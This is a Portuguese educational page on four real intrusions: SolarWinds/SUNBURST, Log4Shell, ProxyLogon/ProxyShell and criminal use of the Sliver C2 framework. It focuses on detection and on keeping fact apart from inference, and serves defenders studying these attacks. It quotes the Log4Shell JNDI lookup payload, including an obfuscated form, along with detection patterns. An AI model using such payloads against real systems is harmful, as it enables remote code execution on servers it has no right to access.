---
title: Casos reais documentados
description: "Quatro ataques reais contados passo a passo (o ataque à cadeia de software da SolarWinds, as falhas Log4Shell e ProxyLogon e o uso criminoso da ferramenta Sliver), para entender como invasões acontecem na prática e o que a defesa poderia ter visto, separando o que foi comprovado do que é suposição."
nivel: avancado
prerequisitos:
  - ameacas/vulnerabilidades
  - ameacas/threat-intel-e-hunting
sidebar:
  order: 4
---

Casos públicos ensinam padrões que se repetem. Ao estudar cada um, separe sempre **o que foi observado** (fato) do **que foi concluído a partir disso** (inferência). Fontes primárias recomendadas: avisos da CISA, relatórios dos fornecedores que investigaram e o [The DFIR Report](https://thedfirreport.com/).

## SolarWinds / SUNBURST (2020)

- **O que aconteceu:** atualizações legítimas e assinadas do SolarWinds Orion (versões 2019.4 HF5 a 2020.2.1) foram adulteradas durante o processo de build e distribuíram o backdoor SUNBURST para milhares de clientes. Só uma fração deles recebeu ações posteriores.
- **Pós-comprometimento:** loaders TEARDROP/RAINDROP, Cobalt Strike e, sobretudo, ataque à identidade: roubo do certificado de assinatura de tokens do AD FS para forjar tokens SAML (**Golden SAML**) e abuso de credenciais de aplicações no Azure AD para acessar e-mails no Microsoft 365.
- **Como foi descoberto:** a FireEye investigava a própria invasão e notou o cadastro de um dispositivo de MFA incomum para um funcionário.
- **Atribuição:** em abril de 2021, o governo dos EUA atribuiu a campanha ao SVR, serviço de inteligência externa da **Rússia** (APT29, também chamado Cozy Bear, NOBELIUM ou Midnight Blizzard).
- **Lição para o SOC:** software confiável e assinado pode ser o vetor (cadeia de suprimentos), e a identidade na nuvem é parte da superfície de ataque. Monitore cadastro de MFA, credenciais adicionadas a aplicações e anomalias de token.

## Log4Shell, CVE-2021-44228 (2021)

- **O que é:** RCE no Apache Log4j 2 (versões 2.0-beta9 a 2.14.1). Registrar em log uma string como `${jndi:ldap://servidor/a}` fazia a aplicação buscar e executar código remoto. CVSS 10, incluída no catálogo KEV.
- **Exploração:** varredura em massa começou poucas horas após a divulgação, com muitas ofuscações (`${${lower:j}ndi:...}`). A correção inicial (2.15.0) era incompleta (CVE-2021-45046); a recomendação passou a ser a 2.17.1 ou superior.
- **Detecção:** strings `${jndi:` e variações nos logs de aplicação, WAF e proxy; e, mais importante, **conexões LDAP/RMI/DNS de saída** partindo de servidores, seguidas de processos filhos inesperados (ex.: `java` gerando shell).
- **Fato x inferência:** encontrar `${jndi:` num log de acesso é fato: houve tentativa. Concluir que o servidor foi comprometido exige evidência da consequência (callback de saída, execução). A maioria dos alertas da época era varredura sem sucesso.

## ProxyLogon (2021) e ProxyShell

- **ProxyLogon:** cadeia no Microsoft Exchange on-premises: CVE-2021-26855 (SSRF sem autenticação) combinada com CVE-2021-26857, CVE-2021-26858 e CVE-2021-27065, levando a execução de código e instalação de **webshells** (variantes do China Chopper em diretórios do OWA/ECP e `aspnet_client`).
- **Atores:** a Microsoft atribuiu a exploração inicial ao grupo HAFNIUM. Após a divulgação, em março de 2021, vários grupos passaram a explorar em massa.
- **ProxyShell** (agosto de 2021): nova cadeia no Exchange (CVE-2021-34473, CVE-2021-34523 e CVE-2021-31207), muito usada por operadores de ransomware.
- **Detecção:** arquivos `.aspx` novos em diretórios do Exchange, `w3wp.exe` gerando `cmd.exe`/`powershell.exe`, requisições anômalas a `/ecp/` e `/owa/`.
- **Lição:** aplicar o patch não remove um webshell já instalado. Depois de uma exploração em massa, corrigir e **caçar** são etapas separadas.

## Sliver: ferramenta legítima, uso adversário

- **O que é:** framework de C2 open source escrito em Go pela Bishop Fox para red teams, com implantes que se comunicam por mTLS, WireGuard, HTTP(S) e DNS.
- **Uso por adversários:** relatórios da Microsoft (2022) e de agências governamentais documentaram o Sliver como alternativa ao Cobalt Strike, usado tanto por criminosos quanto por grupos ligados a Estados.
- **Detecção:** configurações padrão deixam rastros (certificados, perfis HTTP, fingerprints de TLS); regras YARA públicas para os implantes; padrões de beaconing; processos sem assinatura fazendo conexões persistentes de saída.
- **Lição:** "é uma ferramenta de pentest" não encerra a investigação. Confirme se existe um teste autorizado, com escopo e janela, antes de classificar como benigno.

## Como montar o diagrama de um incidente

Represente a cadeia com base em evidências, marcando onde cada elo foi **observado** e onde foi **inferido**:

```text
Acesso inicial → Execução → Persistência → Credenciais → Movimentação lateral → Coleta → Exfiltração/Impacto
   [observado]    [observado]   [inferido]     [observado]        [observado]         [lacuna]    [observado]
```

As lacunas são tão importantes quanto os elos confirmados: elas dizem onde falta telemetria.
